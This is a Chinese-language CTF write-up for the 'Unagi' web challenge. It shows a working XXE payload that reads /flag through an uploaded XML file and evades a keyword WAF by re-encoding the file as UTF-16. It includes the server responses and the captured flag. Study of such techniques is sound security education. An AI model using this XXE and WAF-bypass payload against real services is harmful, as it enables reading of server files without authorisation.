---
layout: null
---

### 题目名称：Unagi

题目来源：CTFHub（原题：CSAWCTF-复赛-2019-Web-Unagi）

题目类别：Web

题目描述：

![首页](Ch-ph-wp27-1.jpg)

![About 页](Ch-ph-wp27-2.jpg)

![User 页](Ch-ph-wp27-3.jpg)

![Upload 页](Ch-ph-wp27-4.jpg)

站点有四个页面：Home、User、Upload、About。

- Home 只有一句 Welcome to the challenge
- User 用 jQuery 加载 userdb.php，显示 Alice 和 Bob 两个用户
- Upload 可以上传 XML，还有一份 sample.xml 格式示例
- About 写着：Flag is located at /flag, come get it

### 解题思路

About 页直接告诉你 flag 在 /flag，而 Upload 页允许上传 XML，并且给了 sample.xml 的格式（users/user/username/password/name/email/group），这基本就是 XXE 的信号：服务端会解析我们上传的 XML，那就可以在 XML 里声明外部实体去读 /flag。

第一次按常规写 `<!DOCTYPE ... <!ENTITY xxe SYSTEM "file:///flag">`，被 WAF 拦了，返回 WAF blocked uploaded file。WAF 是按字节匹配 DOCTYPE、ENTITY、SYSTEM 这些关键字的，所以把整个 XML 编码成 UTF-16 再上传：每个字符中间都会夹一个 \x00，关键字就匹配不到了，而 libxml 看到 BOM 会正常按 UTF-16 解析。

上传成功后发现结果被截断，Name 只显示 `ctfhub{a7b02e4a33de1`，正好 20 个字符，说明 name、email、group 这些字段长度只有 20。换成 intro 字段（User 页上有 Intro 这一项，说明库里存了它，样例里又没有，大概率是不限长的 TEXT），把实体放进 intro，就能读到完整的 flag。

### 详细步骤

1. 依次访问四个页面，About 页给出提示

    ```
    Flag is located at /flag, come get it
    ```

2. 看 sample.xml，确认上传格式

    ```xml
    <?xml version='1.0'?>
    <users>
        <user>
            <username>alice</username>
            <password>passwd1</password>
            <name>Alice</name>
            <email>alice@fakesite.com</email>
            <group>CSAW2019</group>
        </user>
    </users>
    ```

3. 先构造常规 XXE，发现被 WAF 拦

    ```xml
    <?xml version="1.0"?>
    <!DOCTYPE users [<!ENTITY xxe SYSTEM "file:///flag">]>
    <users>
      <user>
        <username>&xxe;</username>
        <password>p</password>
        <name>n</name>
        <email>e@e.com</email>
        <group>g</group>
      </user>
    </users>
    ```

    返回：`WAF blocked uploaded file. Please try again`

4. 把整个 XML 编码成 UTF-16 再上传，绕过 WAF

    ```xml
    <?xml version="1.0" encoding="UTF-16"?>
    <!DOCTYPE users [<!ENTITY xxe SYSTEM "file:///flag">]>
    <users>...</users>
    ```

    ```python
    payload.encode("utf-16")
    ```

    上传成功，返回 Successfully uploaded user profiles.

5. 结果被截断，Name 只显示 20 个字符

    ```
    Name: ctfhub{a7b02e4a33de1
    ```

6. 把实体换到 intro 字段，读完整内容

    ```xml
    <?xml version="1.0" encoding="UTF-16"?>
    <!DOCTYPE users [<!ENTITY xxe SYSTEM "file:///flag">]>
    <users>
      <user>
        <username>h</username>
        <password>p</password>
        <name>n</name>
        <email>e@e.com</email>
        <group>g</group>
        <intro>&xxe;</intro>
      </user>
    </users>
    ```

    页面回显：

    ```
    Intro: ctfhub{29caf3f9a499790f86e07e22}
    ```

    拿到 ctfhub{29caf3f9a499790f86e07e22}，获得flag

### Payload

```
<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE users [<!ENTITY xxe SYSTEM "file:///flag">]><users><user><username>h</username><password>p</password><name>n</name><email>e@e.com</email><group>g</group><intro>&xxe;</intro></user></users>
```

（整个文件按 UTF-16 编码后上传，表单字段名 doc）

### flag

ctfhub{29caf3f9a499790f86e07e22}（flag会变更）

### 总结&反思
